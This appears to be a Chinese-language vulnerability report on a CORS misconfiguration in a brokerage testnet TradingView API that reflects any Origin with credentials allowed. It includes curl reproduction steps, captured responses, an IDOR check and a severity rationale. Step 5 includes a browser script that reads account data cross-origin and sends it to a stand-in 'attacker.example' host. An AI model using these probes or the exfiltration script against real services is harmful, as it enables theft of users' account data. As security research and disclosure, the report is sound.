# 券商交易网关 (sapi-testnet.bybit-aws.com) /tradingview/v2 CORS 反射任意 Origin + ACAC:true

## 目标指纹
- 入口：`https://sapi-testnet.bybit-aws.com/tradingview/v2/accounts`（券商侧 TradingView 账户 API）
- 边缘：AWS CloudFront，DoH(1.1.1.1) 解析到 18.172.52.22 / .42 / .73 / .117；本机 DNS 被代理/fake-ip 污染时用 `--resolve` 固定
- 同族实例：`prd-tv1.vtfs.cloud` `/tradingview/v1`（KB 515）—— 同一套「券商网关 CORS 反射」缺陷的第二次独立部署，说明该问题在券商网关软件族中是系统性的

## 前置条件
1. 观察 CORS 头**无需任何凭据**（配置缺陷本身匿名可复现）。
2. 端到端跨域读取需受害浏览器在该源**自动附带**凭据（Cookie / HTTP 认证）。本服务鉴权走页面 JS 自设的 `Authorization` 头，攻击页既读不到也无法代填 → 实际危害受限（叠加 testnet 环境，定 medium）。
3. curl 必须显式带 `Origin`：默认无该头时服务端不回 CORS 头，容易误判「无漏洞」。

## 复现步骤（只读）

### 1) 预检放行
```bash
curl --noproxy '*' -i -X OPTIONS \
  -H 'Origin: https://evil.example.com' \
  -H 'Access-Control-Request-Method: GET' \
  -H 'Access-Control-Request-Headers: authorization' \
  https://sapi-testnet.bybit-aws.com/tradingview/v2/accounts
```
实测回显：
```
HTTP/1.1 200 OK
access-control-allow-origin: https://evil.example.com
access-control-allow-methods: GET
access-control-allow-headers: authorization
access-control-allow-credentials: true
access-control-max-age: 7200
```

### 2) 实际业务响应同样逐请求反射
```bash
curl --noproxy '*' -i \
  -H 'Origin: https://www.tradingview.com' \
  https://sapi-testnet.bybit-aws.com/tradingview/v2/accounts/1/state
```
实测回显：
```
HTTP/1.1 401 Unauthorized
access-control-allow-origin: https://www.tradingview.com
access-control-allow-credentials: true
access-control-expose-headers: token, X-Signature

{"retCode":10007,"retMsg":"User authentication failed.","result":{},"retExtInfo":{},"time":1793842128556}
```
换 Origin 即换 ACAO → 反射而非固定白名单；401 也照发 CORS 头，说明配置在网关层先于业务。

### 3) 差分判据（三要素，缺一不可）
1. 两个不同 Origin 下 `Access-Control-Allow-Origin` **逐字等于**请求 Origin；
2. `Access-Control-Allow-Credentials: true`；
3. 目标端点确实返回敏感业务体。
   本次第 3 项不成立（统一 401 `retCode=10007`），因此只报配置缺陷，不报数据泄露。

### 4) 顺手排除 IDOR / 越权叠加
```bash
curl --noproxy '*' -i https://sapi-testnet.bybit-aws.com/tradingview/v2/accounts/99999999/state
```
随机 `accountId=99999999` 与真实 `id=1` 的响应体除 `time` 外**逐字节同形**，均为 401 `retCode=10007` → 鉴权先于对象查找，该端点不存在未授权对象读取，别在 IDOR 方向继续投入。

### 5) 浏览器侧（仅在存在 cookie 型凭据时才值得做）
```html
<script>
fetch('https://sapi-testnet.bybit-aws.com/tradingview/v2/accounts', {credentials:'include'})
  .then(r => r.text())
  .then(t => fetch('https://attacker.example/collect?d=' + encodeURIComponent(t)));
</script>
```
判据：Network 面板中响应可被 JS 读取（未被 CORS 拦截）且 body 含账户字段；若仍是 401，只证明配置缺陷。

## 常见失败原因
- **不带 Origin**：无 CORS 头 → 误判。必须 `-H 'Origin: ...'`。
- **走本机代理/Clash**：需 `--noproxy '*'`（Python 用 `urllib.request.ProxyHandler({})`），并用 DoH + `--resolve` 绕开 fake-ip。
- **只测 GET 不测 OPTIONS**：带自定义头 `authorization` 的请求必先预检，预检不放行则后续请求根本发不出去。
- **返回 401 就以为失败**：CORS 头照样在，缺陷成立；但不能据此声称数据泄露。
- **ACAO 反射但 ACAC 缺失/false**：浏览器丢弃带凭据响应，只能利用匿名接口。
- **预检缓存**：`Access-Control-Max-Age: 7200`（2 小时），改配置后别用同一浏览器立即复核。
- **CDN 边缘干扰**：若返回 403 固定小体积 "Request blocked." 或 156KB text/html，是边缘规则/clearance 闸，不是应用层响应，改用真实业务路径或百分号编码再试。

## 定级说明
medium：配置缺陷客观存在、零凭证可复现、覆盖 `/accounts`、`/accounts/{id}/state` 等账户接口；但凭据模型为 JS 设置的 Authorization 头，未取得端到端跨域读回实证，且主机为 testnet，不上 high。